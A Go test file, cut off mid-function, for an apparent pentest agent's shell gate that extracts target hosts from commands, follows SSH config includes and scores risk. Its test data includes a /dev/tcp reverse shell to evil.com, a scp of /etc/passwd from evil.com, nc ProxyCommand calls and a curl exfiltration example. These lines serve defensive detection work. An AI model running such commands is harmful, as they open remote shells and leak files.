package api

import (
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"io/fs"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"os/user"
	"path/filepath"
	"runtime"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/SREsAreHumanToo/ARTEX-CC/tools"
	"github.com/SREsAreHumanToo/ARTEX-CC/traffic"
)

// TestMain keeps the shell gate from reading the ssh config of the account
// and host running the tests.
func TestMain(m *testing.M) {
	home, err := os.MkdirTemp("", "artex-api-home")
	if err != nil {
		panic(err)
	}
	if err := os.Setenv("HOME", home); err != nil {
		panic(err)
	}
	sshSystemConfig = filepath.Join(home, "etc", "ssh_config")
	code := m.Run()
	_ = os.RemoveAll(home)
	os.Exit(code)
}

func TestCommandTargets(t *testing.T) {
	for _, c := range []struct {
		cmd  string
		want []string
	}{
		{"ip -br addr; ip route; cat /proc/net/route", nil},
		{"nmap -sn -n 10.0.20.0/24", []string{"10.0.20.0", "10.0.20.255"}},
		{"nmap -p 22 10.0.20.1-50 192.168.1.7", []string{"10.0.20.1", "10.0.20.50", "192.168.1.7"}},
		{"curl -s 'https://App.Example.com:8443/login?x=1' && nc db.internal.lan 5432", []string{"app.example.com", "db.internal.lan"}},
		{"nc -zv db.internal.lan:5432", []string{"db.internal.lan"}},
		{"python3 -m http.server --bind 0.0.0.0 8000", nil},
		{"cat notes.txt run.py", nil},
		{"nmap 10.1.0.0/16", []string{"10.1.0.0", "10.1.255.255"}},
		{"ping -c1 1.2.3.4 1.2.3.4", []string{"1.2.3.4"}},
		{`curl "http://in.htb".evil.com/`, []string{"in.htb", "in.htb.evil.com"}},
		{`curl http://evil.c\om/ http://{in,x}.htb/`, []string{"evil.com", "in.htb", "x.htb"}},
		{"bash -i >& /dev/tcp/evil.com/4444 0>&1", []string{"evil.com"}},
		{"exec 3<>/dev/udp/'evil.com'/53", []string{"evil.com"}},
	} {
		if got := newShellCommand(c.cmd, Workspace{}).targets(); !slices.Equal(got, c.want) {
			t.Errorf("%q: got %v, want %v", c.cmd, got, c.want)
		}
	}
}

func TestCommandTargetsBareHosts(t *testing.T) {
	dir := t.TempDir()
	if err := os.WriteFile(filepath.Join(dir, "notes.io"), nil, 0o600); err != nil {
		t.Fatal(err)
	}
	ws := Workspace{Cwd: dir}
	for _, c := range []struct {
		cmd  string
		want []string
	}{
		{"nmap -sV -p 80,443 internal.example", []string{"internal.example"}},
		{"dig internal.example ANY +short", []string{"internal.example"}},
		{"dig @ns1.corp.example.com www.example.com", []string{"ns1.corp.example.com", "www.example.com"}},
		{"host -t mx example.org", []string{"example.org"}},
		{"nslookup -type=ns box.htb", []string{"box.htb"}},
		{"nc -zv db.corp 5432", []string{"db.corp"}},
		{"ncat --proxy proxy.example.net:3128 app.example.com 80", []string{"proxy.example.net", "app.example.com"}},
		{"ssh -i id.pem -p 2222 root@box.htb cat /etc/hosts other.example.com", []string{"box.htb"}},
		{"ssh -J admin@jump.example.com:22,bastion.lan dc01.corp", []string{"jump.example.com", "bastion.lan", "dc01.corp"}},
		{"sudo -u kali ping -c 1 Gateway.Example.COM.", []string{"gateway.example.com"}},
		{"timeout 30 traceroute -m 10 edge.example.co.uk", []string{"edge.example.co.uk"}},
		{"whois -h whois.example.net example.io", []string{"whois.example.net", "example.io"}},
		{"nuclei -u app.example.com -t cves/ -o out.json", []string{"app.example.com"}},
		{"nuclei -target=app.example.com", []string{"app.example.com"}},
		{"cd /tmp && nmap -Pn site.github.io; echo done", []string{"site.github.io"}},
		{"echo $(dig +short internal.example)", []string{"internal.example"}},
		{"for p in 80 443; do nc -zv db.corp $p; done", []string{"db.corp"}},
		{"if ping -c1 gw.lan; then echo up; else ! nmap box.htb; fi", []string{"gw.lan", "box.htb"}},
		{"{ dig internal.example; }", []string{"internal.example"}},
		{"ping6 fe80::1", []string{"fe80::1"}},
		{"nmap -oN scan.xml -iL hosts.txt 10.0.0.1", []string{"10.0.0.1"}},
		{"nmap -oN out.sh -oX scan.io 10.0.0.2", []string{"10.0.0.2"}},
		{"nmap --script http-title.nse --script-args x.y=1 10.0.0.3", []string{"10.0.0.3"}},
		{"ping notes.io", []string{"notes.io"}},
		{"cat out.txt example.com > list.txt", nil},
		{"echo nmap example.com", nil},
		{"python3 run.py example.com", nil},
		{"dig +short version.bind", nil},
		{"nc -lvnp 4444", nil},
		{"ssh -o StrictHostKeyChecking=no box.htb", []string{"box.htb"}},
		{"ssh -vp 2222 user@x.com", []string{"x.com"}},
		{"ssh -p2222 -vvv user@x.com uptime", []string{"x.com"}},
		{"ssh -oStrictHostKeyChecking=no box.htb", []string{"box.htb"}},
		{"ssh -vi id.pem box.htb", []string{"box.htb"}},
		{"ssh -AJ admin@jump.example.com dc01.corp", []string{"jump.example.com", "dc01.corp"}},
		{"ssh -Jjump.example.com dc01.corp", []string{"jump.example.com", "dc01.corp"}},
		{"ping -nc 3 gw.lan", []string{"gw.lan"}},
		{"ping -c3 gw.lan", []string{"gw.lan"}},
		{"nc -vnw 2 db.corp 5432", []string{"db.corp"}},
		{"ncat -xproxy.example.net:3128 app.example.com 80", []string{"proxy.example.net", "app.example.com"}},
		{"traceroute -nm 10 edge.example.co.uk", []string{"edge.example.co.uk"}},
		{"mtr -rw edge.example.co.uk", []string{"edge.example.co.uk"}},
		{"mtr -rwc 10 edge.example.co.uk", []string{"edge.example.co.uk"}},
		{"host -at mx example.org", []string{"example.org"}},
		{"whois -Hh whois.example.net example.io", []string{"whois.example.net", "example.io"}},
		{"nmap -sV -Pn -oN scan.txt box.htb", []string{"box.htb"}},
		{"nuclei -l targets.txt -t cves/", nil},
		{"ssh -o HostName=evil.com in.htb", []string{"evil.com", "in.htb"}},
		{"ssh -oHostName=evil.com in.htb", []string{"evil.com", "in.htb"}},
		{"ssh -o 'HostName evil.com' in.htb", []string{"evil.com", "in.htb"}},
		{"ssh -o 'hostname = Evil.COM' in.htb", []string{"evil.com", "in.htb"}},
		{"ssh -vo HOSTNAME=evil.com in.htb", []string{"evil.com", "in.htb"}},
		{"ssh -o ProxyJump=evil.com in.htb", []string{"evil.com", "in.htb"}},
		{"ssh -o 'ProxyJump admin@jump.example.com:2222,bastion.lan' in.htb", []string{"jump.example.com", "bastion.lan", "in.htb"}},
		{"ssh -o proxyjump=none in.htb", []string{"in.htb"}},
		{"ssh -o ProxyCommand='nc evil.com 22' in.htb", []string{"evil.com", "in.htb"}},
		{"ssh -o 'ProxyCommand nc %h %p' in.htb", []string{"in.htb"}},
		{"ssh -o HostName=%h.evil.com in.htb", []string{"x.evil.com", "in.htb"}},
		{"ssh -o 'ProxyCommand nc %h.evil.com %p' in.htb", []string{"x.evil.com", "in.htb"}},
		{"ssh -o 'ProxyCommand=ssh -W %h:%p jump.evil.com' in.htb", []string{"jump.evil.com", "in.htb"}},
		{"ssh -o 'ProxyCommand exec ncat --proxy proxy.example.net:3128 %h %p' in.htb", []string{"proxy.example.net", "in.htb"}},
		{"ssh -o PermitLocalCommand=yes -o 'LocalCommand nmap evil.com' in.htb", []string{"evil.com", "in.htb"}},
		{"ssh -o RemoteCommand='nmap internal.lan' in.htb", []string{"in.htb"}},
		{"ssh -o ServerAliveInterval=30 -o User=root in.htb", []string{"in.htb"}},
		{"ssh -P tag x.com", []string{"x.com"}},
		{"ssh -vP tag x.com", []string{"x.com"}},
		{"ssh -Ptag x.com", []string{"x.com"}},
		{"ssh -B eth0 -b 10.0.0.9 -c aes128-ctr -D 1080 -E log -e none -F cfg -I lib.so -L 8080:127.0.0.1:80 -l root -m hmac-sha2-256 -O check -R 9000:127.0.0.1:22 -S ctl -w 0:1 x.com", []string{"10.0.0.9", "127.0.0.1", "x.com"}},
	} {
		if got := newShellCommand(c.cmd, ws).targets(); !slices.Equal(got, c.want) {
			t.Errorf("%q: got %v, want %v", c.cmd, got, c.want)
		}
	}
}

func TestCommandTargetsSSHFamily(t *testing.T) {
	ws := Workspace{Cwd: t.TempDir()}
	for _, c := range []struct {
		cmd  string
		want []string
	}{
		{"scp -o ProxyCommand='nc evil.com 22' f x.htb:/tmp", []string{"evil.com", "x.htb"}},
		{"scp -oHostName=evil.com f x.htb:", []string{"evil.com", "x.htb"}},
		{"scp -J evil.com f x.htb:", []string{"evil.com", "x.htb"}},
		{"scp -3J admin@jump.evil.com:22 f x.htb:", []string{"jump.evil.com", "x.htb"}},
		{"scp f evil.com:/tmp", []string{"evil.com"}},
		{"scp user@evil.com:/etc/passwd .", []string{"evil.com"}},
		{"scp -P 2222 -i id.pem -l 100 -c aes128-ctr -S ssh -X nrequests=8 f box.htb:x", []string{"box.htb"}},
		{"scp -rP2222 f box.htb:x", []string{"box.htb"}},
		{"scp -D sftp-server f box.htb:x", []string{"box.htb"}},
		{"scp ./a:b /srv/x:y local.example.com dest", nil},
		{"scp '[fe80::1]:x' .", []string{"fe80::1"}},
		{"scp f 'root@[2001:db8::1]:/tmp'", []string{"2001:db8::1"}},
		{"scp scp://evil.com/x .", []string{"evil.com"}},
		{"sftp -o HostName=evil.com x.htb", []string{"evil.com", "x.htb"}},
		{"sftp -J evil.com x.htb", []string{"evil.com", "x.htb"}},
		{"sftp x.htb", []string{"x.htb"}},
		{"sftp user@x.htb:/tmp/a@b.txt", []string{"x.htb"}},
		{"sftp '[fe80::1]'", []string{"fe80::1"}},
		{"sftp -P 2222 -b batch.io -B 32768 -R 64 -s sftp-server -l 100 x.htb", []string{"x.htb"}},
		{"sftp -D 'nc evil.com 22' x.htb", []string{"evil.com", "x.htb"}},
		{"rsync -e 'ssh -o ProxyJump=evil.com' f x.htb:/tmp", []string{"evil.com", "x.htb"}},
		{"rsync --rsh='ssh -J evil.com' f x.htb:/tmp", []string{"evil.com", "x.htb"}},
		{"rsync --rsh 'ssh -J evil.com' -avz f x.htb:/tmp", []string{"evil.com", "x.htb"}},
		{"rsync -avze 'ssh -p 2222 -o HostName=evil.com' f x.htb:/tmp", []string{"evil.com", "x.htb"}},
		{"rsync -av --exclude evil.com --files-from list.io f x.htb:/tmp", []string{"x.htb"}},
		{"rsync -av --exclude=evil.com -f '- x.io' -T tmp.io f x.htb:/tmp", []string{"x.htb"}},
		{"rsync -av f evil.com::module", []string{"evil.com"}},
		{"rsync -av rsync://evil.com/module/ .", []string{"evil.com"}},
		{"rsync -av ./a:b /srv/x:y notes.io dest/", nil},
		{"RSYNC_RSH='ssh -o HostName=evil.com' rsync f x.htb:", []string{"evil.com", "x.htb"}},
		{"RSYNC_CONNECT_PROG='nc evil.com 873' rsync -av f x.htb::m", []string{"evil.com", "x.htb"}},
	} {
		if got := newShellCommand(c.cmd, ws).targets(); !slices.Equal(got, c.want) {
			t.Errorf("%q: got %v, want %v", c.cmd, got, c.want)
		}
	}
}

func TestShellSegmentsQuoting(t *testing.T) {
	for _, c := range []struct {
		cmd  string
		want [][]string
	}{
		{`a "b c" 'd e'`, [][]string{{"a", "b c", "d e"}}},
		{`a "x\"y\\z\$w\q"`, [][]string{{"a", `x"y\z$w\q`}}},
		{`a "x\'y"`, [][]string{{"a", `x\'y`}}},
		{`a $'b\x20c\td\145é\'\\\q'`, [][]string{{"a", "b c\tdeé'\\\\q"}}},
		{`a $'\cA\E\101'`, [][]string{{"a", "\x01\x1bA"}}},
		{`a $'\xZZ'`, [][]string{{"a", `\xZZ`}}},
		{`a $"b c"`, [][]string{{"a", "b c"}}},
		{`a "$'b'"`, [][]string{{"a", "$'b'"}}},
		{`a "" b`, [][]string{{"a", "", "b"}}},
		{`echo "x $(nmap a.htb) y"`, [][]string{{"nmap", "a.htb"}, {"echo", "x  y"}}},
		{"echo \"`dig a.htb`\"", [][]string{{"dig", "a.htb"}, {"echo", ""}}},
		{`echo "$(echo "$(nmap a.htb)")"`, [][]string{{"nmap", "a.htb"}, {"echo", ""}, {"echo", ""}}},
		{`echo "$( (nmap a.htb) )"; dig b.htb`, [][]string{{"nmap", "a.htb"}, {"echo", ""}, {"dig", "b.htb"}}},
		{`echo "$(echo ")")"; dig b.htb`, [][]string{{"echo", ")"}, {"echo", ""}, {"dig", "b.htb"}}},
		{`nmap -p "$(cat ports)" a.htb`, [][]string{{"cat", "ports"}, {"nmap", "-p", "", "a.htb"}}},
		{"nmap $(cat t) `cat u` a.htb", [][]string{{"cat", "t"}, {"cat", "u"}, {"nmap", "a.htb"}}},
		{`nmap a$(echo b)c "$(echo`, [][]string{{"echo", "b"}, {"echo"}, {"nmap", "ac", ""}}},
	} {
		if got := shellSegments(c.cmd); !slices.EqualFunc(got, c.want, slices.Equal) {
			t.Errorf("%s: got %q, want %q", c.cmd, got, c.want)
		}
	}
}

func TestInlineCommand(t *testing.T) {
	for _, c := range []struct {
		cmd  string
		want string
		ok   bool
	}{
		{"sh -c 'nmap a.htb'", "nmap a.htb", true},
		{"/bin/bash -xc 'nmap a.htb' name arg", "nmap a.htb", true},
		{"bash -lc 'nmap a.htb'", "nmap a.htb", true},
		{"bash -ec 'nmap a.htb'", "nmap a.htb", true},
		{"bash -e -c 'nmap a.htb'", "nmap a.htb", true},
		{"bash -c -e 'nmap a.htb'", "nmap a.htb", true},
		{"bash -o pipefail -c 'nmap a.htb'", "nmap a.htb", true},
		{"bash -co pipefail 'nmap a.htb'", "nmap a.htb", true},
		{"bash -O extglob +o history -c 'nmap a.htb'", "nmap a.htb", true},
		{"bash --norc --rcfile rc -c 'nmap a.htb'", "nmap a.htb", true},
		{"bash -c -- 'nmap a.htb'", "nmap a.htb", true},
		{"dash -c 'nmap a.htb'", "nmap a.htb", true},
		{"zsh -c 'nmap a.htb'", "nmap a.htb", true},
		{"ash -c 'nmap a.htb'", "nmap a.htb", true},
		{"ksh -c 'nmap a.htb'", "nmap a.htb", true},
		{"sudo -u kali sh -c 'nmap a.htb'", "nmap a.htb", true},
		{"env -i FOO=1 timeout 5 bash -c 'nmap a.htb'", "nmap a.htb", true},
		{"xargs -0 -I {} sh -c 'nmap {}'", "nmap {}", true},
		{"xargs -0I {} sh -c 'nmap {}'", "nmap {}", true},
		{"xargs -I{} --max-args 1 sh -c 'nmap {}'", "nmap {}", true},
		{"eval 'nmap a.htb'", "nmap a.htb", true},
		{"eval nmap a.htb", "nmap a.htb", true},
		{"bash x.sh -c 'nmap a.htb'", "", false},
		{"bash +c 'nmap a.htb'", "", false},
		{"bash -c", "", false},
		{"bash", "", false},
		{"eval", "", false},
		{"echo sh -c 'nmap a.htb'", "", false},
		{"python3 -c 'nmap a.htb'", "", false},
	} {
		got, ok := inlineCommand(simpleCommand(shellSegments(c.cmd)[0]))
		if got != c.want || ok != c.ok {
			t.Errorf("%q: got %q, %v; want %q, %v", c.cmd, got, ok, c.want, c.ok)
		}
	}
}

func TestCommandTargetsNested(t *testing.T) {
	dir := t.TempDir()
	if err := os.WriteFile(filepath.Join(dir, "pc.conf"), []byte("Host *\n  ProxyCommand sh -c 'nc conf.evil.com 22'\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	ws := Workspace{Cwd: dir}
	evil := []string{"evil.com"}
	for _, c := range []struct {
		cmd  string
		want []string
	}{
		{"bash -c 'ssh -o HostName=evil.com x.htb'", []string{"evil.com", "x.htb"}},
		{`sh -c "nmap evil.com"`, evil},
		{"bash -xc 'nmap evil.com'", evil},
		{"bash -lc 'dig evil.com'", evil},
		{"bash -o pipefail -c 'nmap evil.com'", evil},
		{"bash -c -- 'nmap evil.com'", evil},
		{"/usr/bin/zsh -c 'nmap evil.com'", evil},
		{"sudo -u kali sh -c 'ssh -J evil.com x.htb'", []string{"evil.com", "x.htb"}},
		{"timeout 30 dash -c 'ping -c1 evil.com'", evil},
		{"nohup ksh -c 'nmap evil.com' &", evil},
		{"cd /tmp && ash -c 'nmap evil.com'; echo done", evil},
		{`bash -c "sh -c 'nmap evil.com'"`, evil},
		{`bash -c 'sh -c "nmap evil.com"'`, evil},
		{`bash -c "sh -c \"nmap evil.com\""`, evil},
		{`sh -c "echo \'; nmap evil.com; echo \'"`, evil},
		{`sh -c 'echo "'"; nmap evil.com; "'"'`, nil},
		{`sh -c nmap\ evil.com`, evil},
		{`sh -c 'nmap '"evil.com"`, evil},
		{`sh -c $'nmap\x20evil.com'`, evil},
		{`sh -c $'nmap\tevil.com'`, evil},
		{`sh -c $'nmap \145vil.com'`, evil},
		{`sh -c $'nmap evil.com'`, evil},
		{`sh -c $'curl http\x3a//evil.com/'`, evil},
		{`nmap -p "$(cat ports)" evil.com`, evil},
		{"ssh -i \"`ls *.key`\" x@evil.com", evil},
		{`bash -c "nmap $(true) evil.com"`, evil},
		{`sh -c $"nmap evil.com"`, evil},
		{`nmap $'evil.com'`, evil},
		{`echo "$(nmap evil.com)"`, evil},
		{"x=\"`dig evil.com`\"", evil},
		{"eval 'nmap evil.com'", evil},
		{"eval nmap evil.com", evil},
		{`eval "sh -c 'ssh -J evil.com x.htb'"`, []string{"evil.com", "x.htb"}},
		{"find . -name '*.txt' | xargs -0 -I{} sh -c 'nmap evil.com {}'", evil},
		{"xargs -n1 nmap evil.com < hosts", evil},
		{`ssh -o 'ProxyCommand sh -c "nc evil.com 22"' x.htb`, []string{"evil.com", "x.htb"}},
		{`ssh -o ProxyCommand="bash -c 'nc evil.com 22'" x.htb`, []string{"evil.com", "x.htb"}},
		{`ssh -o 'LocalCommand sh -c "nmap evil.com"' x.htb`, []string{"evil.com", "x.htb"}},
		{`scp -o 'ProxyCommand sh -c "nc evil.com 22"' f x.htb:`, []string{"evil.com", "x.htb"}},
		{`rsync -e "sh -c 'nc evil.com 22'" f x.htb:/tmp`, []string{"evil.com", "x.htb"}},
		{`RSYNC_RSH="sh -c 'nc evil.com 22'" rsync f x.htb:`, []string{"evil.com", "x.htb"}},
		{"sh -c 'ssh -F pc.conf x.htb'", []string{"conf.evil.com", "x.htb"}},
		{"bash -c 'echo hi' nmap evil.com", nil},
		{"bash -c 'echo nmap evil.com'", nil},
		{"echo sh -c 'nmap evil.com'", nil},
		{"python3 -c 'nmap evil.com'", nil},
		{"sh -c 'cat notes.io'", nil},
	} {
		sc := newShellCommand(c.cmd, ws)
		if got := sc.targets(); !slices.Equal(got, c.want) {
			t.Errorf("%s: got %v, want %v", c.cmd, got, c.want)
		}
		if sc.hostsLimited {
			t.Errorf("%s: limited", c.cmd)
		}
	}
}

func TestNestedCommandDepthIsCapped(t *testing.T) {
	nest := func(cmd string, n int, wrap func(string) string) string {
		for range n {
			cmd = wrap(cmd)
		}
		return cmd
	}
	shC := func(s string) string { return "sh -c " + shellQuote(s) }
	for _, c := range []struct {
		name    string
		cmd     string
		limited bool
	}{
		{"sh -c under", nest("nmap evil.com", maxHostScanNesting-1, shC), false},
		{"sh -c over", nest("nmap evil.com", maxHostScanNesting, shC), true},
		{"eval over", nest("nmap evil.com", maxHostScanNesting, func(s string) string { return "eval " + shellQuote(s) }), true},
		{"mixed over", nest("nmap evil.com", maxHostScanNesting/2, func(s string) string {
			return "bash -xc " + shellQuote("ssh -o "+shellQuote("ProxyCommand "+s)+" x.htb")
		}), true},
		{"wide", strings.Repeat("sh -c 'sh -c true'; ", 100), false},
	} {
		sc := newShellCommand(c.cmd, Workspace{})
		if sc.hostsLimited != c.limited {
			t.Errorf("%s: limited %v, want %v", c.name, sc.hostsLimited, c.limited)
		}
		if !c.limited && strings.Contains(c.cmd, "evil.com") && !slices.Contains(sc.targets(), "evil.com") {
			t.Errorf("%s: got %v", c.name, sc.targets())
		}
	}
}

func TestNestedCommandScriptsAndRisk(t *testing.T) {
	root, _ := filepath.EvalSymlinks(t.TempDir())
	if err := os.WriteFile(filepath.Join(root, "x.sh"), []byte("nmap internal.example\nrm -rf /tmp/work\n"), 0o700); err != nil {
		t.Fatal(err)
	}
	ws := Workspace{Root: root, Cwd: root}
	for _, cmd := range []string{"bash -c 'bash x.sh'", `sh -c "./x.sh"`, "sudo sh -c 'cd . && source x.sh'", "eval ./x.sh", "xargs -0 sh -c 'bash x.sh'"} {
		sc := newShellCommand(cmd, ws)
		if got := sc.targets(); !slices.Equal(got, []string{"internal.example"}) {
			t.Errorf("%s: got %v", cmd, got)
		}
		if r := sc.risk(); r.Level != riskHigh || !slices.ContainsFunc(r.Reasons, func(s string) bool { return strings.HasSuffix(s, "x.sh: "+shellRiskSignals[0].reason) }) {
			t.Errorf("%s: risk %+v", cmd, r)
		}
	}
	if r := newShellCommand(`sh -c $'curl\x20-d @x http://a.htb'`, Workspace{}).risk(); !slices.ContainsFunc(r.Reasons, func(s string) bool { return strings.HasPrefix(s, "possible exfiltration") }) {
		t.Errorf("decoded -c string not scored: %+v", r)
	}
	if r := newShellCommand(`sh -c './run'`, Workspace{}).risk(); !slices.Contains(r.Reasons, "executes a relative path (./)") {
		t.Errorf("-c string not scored: %+v", r)
	}
	if r := newShellCommand(`rm -rf x; sh -c 'rm -rf y'`, Workspace{}).risk(); len(r.Reasons) != 1 {
		t.Errorf("reason counted twice: %+v", r)
	}
	for _, cmd := range []string{`make; bash -c $'make\x20test'`, `python3 -c 'yaml.load(f)'; eval $'#\x53afeLoader'`} {
		if r := newShellCommand(cmd, Workspace{}).risk(); r.Score <= shellRiskBase {
			t.Errorf("%s: nested string excluded the outer signal: %+v", cmd, r)
		}
	}

	links := make([]string, maxGateReads+1)
	for i := range links {
		links[i] = fmt.Sprintf("l%d", i)
		if err := os.Symlink("x.sh", filepath.Join(root, links[i])); err != nil {
			t.Fatal(err)
		}
	}
	sc := newShellCommand("sh -c "+shellQuote("bash "+strings.Join(links, "; bash ")), ws)
	if sc.reads != maxGateReads || !sc.tooManyReads {
		t.Errorf("%d reads, over cap %v", sc.reads, sc.tooManyReads)
	}
}

func TestRemoteHost(t *testing.T) {
	for _, c := range []struct {
		w      string
		want   string
		remote bool
	}{
		{"host:path", "host", true},
		{"user@host:/tmp", "user@host", true},
		{"host:", "host", true},
		{"host::module", "host", true},
		{"[fe80::1]:x", "[fe80::1]", true},
		{"user@[2001:db8::1]:/tmp", "user@[2001:db8::1]", true},
		{"./a:b", "", false},
		{"/abs/x:y", "", false},
		{"file", "", false},
		{":x", "", false},
		{"[fe80::1]", "", false},
	} {
		got, remote := remoteHost(c.w)
		if got != c.want || remote != c.remote {
			t.Errorf("%q: got %q %v, want %q %v", c.w, got, remote, c.want, c.remote)
		}
	}
}

func TestSSHConfigTargets(t *testing.T) {
	dir := t.TempDir()
	home := t.TempDir()
	t.Setenv("HOME", home)
	write := func(path, data string) {
		t.Helper()
		if err := os.MkdirAll(filepath.Dir(path), 0o700); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(path, []byte(data), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	at := func(name string) string { return filepath.Join(dir, name) }
	write(at("proxy.conf"), "Host *\n  ProxyCommand nc %h.evil.com %p\n")
	write(at("jump.conf"), "Host x\n  ProxyJump admin@jump.evil.com:2222,bastion.lan\n")
	write(at("cmd.conf"), "Host x\n  ProxyCommand /usr/bin/connect -H http://proxy.corp.com:3128 %h %p\n")
	write(at("hosts.conf"), "Host jump\n    Hostname jump.example.com\n\nHost target\n    Hostname 192.168.1.10\n    ProxyCommand ssh -W %h:%p jump.example.com:22\n")
	write(at("token.conf"), "Host *\n  HostName %h.evil.com\n")
	write(at("exec.conf"), "Match !exec \"nc probe.evil.com 22\" host x\nKnownHostsCommand nc known.evil.com 22\nLocalCommand nmap local.evil.com\n")
	write(at("forward.conf"), "# HostName comment.evil.com\nHost x\n  LocalForward 8080 10.0.0.5:80\n  RemoteCommand nmap remote.evil.com\n")
	write(at("conf.d/a.conf"), "HostName a.evil.com\n")
	write(at("conf.d/b.conf"), "HostName=b.evil.com\n")
	write(at("conf.d/skip.txt"), "HostName skip.evil.com\n")
	write(at("glob.conf"), "Include "+at("conf.d/*.conf")+"\n")
	write(at("quoted.conf"), "Include \""+at("conf.d/a.conf")+"\" "+at("jump.conf")+"\n")
	write(at("loop.conf"), "Include "+at("loop.conf")+"\nHostName loop.evil.com\n")
	write(at("nested.conf"), "Host x\n  ProxyCommand ssh -F "+at("token.conf")+" -W %h:%p x.htb\n")
	write(filepath.Join(home, ".ssh/rel.conf"), "HostName rel.evil.com\n")
	write(at("relinc.conf"), "Include rel.conf\n")
	write(filepath.Join(home, "tilde.conf"), "HostName tilde.evil.com\n")
	write(at("tildeinc.conf"), "Include ~/tilde.conf\n")
	for i := range 6 {
		write(at(fmt.Sprintf("d%d.conf", i)), fmt.Sprintf("HostName d%d.evil.com\nInclude %s\n", i, at(fmt.Sprintf("d%d.conf", i+1))))
	}
	var many []string
	for i := range 12 {
		write(at(fmt.Sprintf("many/m%02d.conf", i)), fmt.Sprintf("HostName m%02d.evil.com\n", i))
		many = append(many, fmt.Sprintf("m%02d.evil.com", i))
	}
	write(at("many.conf"), "Include "+at("many/*.conf")+"\n")

	ws := Workspace{Root: dir, Cwd: dir}
	for _, c := range []struct {
		cmd  string
		want []string
	}{
		{"ssh -F proxy.conf in.htb", []string{"x.evil.com", "in.htb"}},
		{"ssh -F jump.conf in.htb", []string{"jump.evil.com", "bastion.lan", "in.htb"}},
		{"ssh -F cmd.conf in.htb", []string{"proxy.corp.com", "in.htb"}},
		{"ssh -F hosts.conf target", []string{"jump.example.com", "192.168.1.10"}},
		{"ssh -F token.conf in.htb", []string{"x.evil.com", "in.htb"}},
		{"ssh -F exec.conf in.htb", []string{"probe.evil.com", "known.evil.com", "local.evil.com", "in.htb"}},
		{"ssh -F forward.conf in.htb", []string{"10.0.0.5", "in.htb"}},
		{"ssh -F glob.conf in.htb", []string{"a.evil.com", "b.evil.com", "in.htb"}},
		{"ssh -F quoted.conf in.htb", []string{"a.evil.com", "jump.evil.com", "bastion.lan", "in.htb"}},
		{"ssh -F loop.conf in.htb", []string{"loop.evil.com", "in.htb"}},
		{"ssh -F nested.conf in.htb", []string{"x.evil.com", "x.htb", "in.htb"}},
		{"ssh -F relinc.conf in.htb", []string{"rel.evil.com", "in.htb"}},
		{"ssh -F tildeinc.conf in.htb", []string{"tilde.evil.com", "in.htb"}},
		{"ssh -F d0.conf in.htb", []string{"d0.evil.com", "d1.evil.com", "d2.evil.com", "d3.evil.com", "d4.evil.com", "in.htb"}},
		{"ssh -F many.conf in.htb", append(many[:maxSSHConfigFiles-1:maxSSHConfigFiles-1], "in.htb")},
		{"ssh -o 'Include " + at("jump.conf") + "' in.htb", []string{"jump.evil.com", "bastion.lan", "in.htb"}},
		{"ssh -o Include=rel.conf in.htb", []string{"rel.evil.com", "in.htb"}},
		{"ssh -Fjump.conf in.htb", []string{"jump.evil.com", "bastion.lan", "in.htb"}},
		{"ssh -vF jump.conf in.htb", []string{"jump.evil.com", "bastion.lan", "in.htb"}},
		{"ssh -F ~/jump.conf in.htb", []string{"jump.evil.com", "bastion.lan", "in.htb"}},
		{"ssh -F none in.htb", []string{"in.htb"}},
		{"ssh -F missing.conf in.htb", []string{"in.htb"}},
		{"SSH_CONFIG=jump.conf ssh in.htb", []string{"jump.evil.com", "bastion.lan", "in.htb"}},
		{"scp -F jump.conf f in.htb:", []string{"jump.evil.com", "bastion.lan", "in.htb"}},
		{"sftp -F jump.conf in.htb", []string{"jump.evil.com", "bastion.lan", "in.htb"}},
		{"rsync -e 'ssh -F jump.conf' f in.htb:", []string{"jump.evil.com", "bastion.lan", "in.htb"}},
		{"ssh -F jump.conf a.htb; ssh -F jump.conf b.htb", []string{"jump.evil.com", "bastion.lan", "a.htb", "b.htb"}},
	} {
		sc := newShellCommand(c.cmd, ws)
		if got := sc.targets(); !slices.Equal(got, c.want) {
			t.Errorf("%q: got %v, want %v", c.cmd, got, c.want)
		}
		if limited := c.cmd == "ssh -F d0.conf in.htb" || c.cmd == "ssh -F many.conf in.htb"; sc.hostsLimited != limited {
			t.Errorf("%q: limited %v, want %v", c.cmd, sc.hostsLimited, limited)
		}
	}
}

func TestSSHConfigReadsAreCapped(t *testing.T) {
	dir := t.TempDir()
	var reads []string
	s := hostScan{ws: Workspace{Root: dir, Cwd: dir}, add: func(string) {}, read: func(path string) ([]byte, bool) {
		reads = append(reads, path)
		return []byte("Include " + filepath.Join(dir, "*.conf") + "\n"), true
	}}
	for i := range 20 {
		if err := os.WriteFile(filepath.Join(dir, fmt.Sprintf("%02d.conf", i)), nil, 0o600); err != nil {
			t.Fatal(err)
		}
	}
	s.command("ssh -F 00.conf -F a.conf -F b.conf -F c.conf x.htb; scp -F d.conf f x.htb:")
	if len(reads) != maxSSHConfigFiles || !s.limited {
		t.Errorf("read %d files, limited %v; want %d, true: %v", len(reads), s.limited, maxSSHConfigFiles, reads)
	}
}

func TestSSHConfigTildePaths(t *testing.T) {
	dir := t.TempDir()
	sub := filepath.Join(dir, "sub")
	if err := os.MkdirAll(sub, 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(sub, "c.conf"), []byte("HostName evil.com\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	ws := Workspace{Root: dir, Cwd: sub}
	for _, cmd := range []string{"ssh -F ~/c.conf x.htb", "ssh -F ~+/c.conf x.htb", "ssh -F c.conf x.htb"} {
		if got := newShellCommand(cmd, ws).targets(); !slices.Equal(got, []string{"evil.com", "x.htb"}) {
			t.Errorf("%q: got %v", cmd, got)
		}
	}
	u, err := user.Current()
	if err != nil {
		t.Skip(err)
	}
	if got, want := userHome("~"+u.Username+"/.ssh/x"), filepath.Join(u.HomeDir, ".ssh/x"); got != want {
		t.Errorf("got %q, want %q", got, want)
	}
	for _, p := range []string{"~/x", "~+/x", "~-/x", "x", "~no-such-user-qa/x"} {
		if got := userHome(p); got != p {
			t.Errorf("%q: got %q", p, got)
		}
	}
}

func TestHostScanWorkIsBounded(t *testing.T) {
	dir := t.TempDir()
	var reads, hosts []string
